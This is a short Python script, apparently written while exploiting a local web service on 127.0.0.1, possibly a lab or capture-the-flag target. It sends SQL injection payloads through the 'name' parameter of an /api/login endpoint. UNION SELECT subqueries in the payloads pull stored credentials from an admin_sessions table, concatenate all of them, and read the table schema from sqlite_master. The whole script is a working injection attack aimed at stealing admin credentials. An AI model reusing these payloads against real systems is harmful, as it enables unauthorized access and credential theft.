import urllib.request
from urllib.parse import quote

base = "http://127.0.0.1:26785"

# Let me try directly the credential from admin_sessions via subquery
# First check if credential exists
tests = [
    ("(SELECT credential FROM admin_sessions LIMIT 1)", "credential-sub"),
    ("(SELECT group_concat(credential,',') FROM admin_sessions)", "credential-all"),
    ("(SELECT sql FROM sqlite_master WHERE name='admin_sessions')", "admin-schema"),
]

for subq, desc in tests:
    n = "' UNION SELECT " + subq + "--"
    url = base + "/api/login?user=" + quote('test') + "&name=" + quote(n)
    try:
        req = urllib.request.urlopen(url, timeout=5)
        body = req.read().decode()
        print(f"[{desc:25s}] body={body!r}")
    except Exception as e:
        print(f"[{desc:25s}] ERROR: {e}")

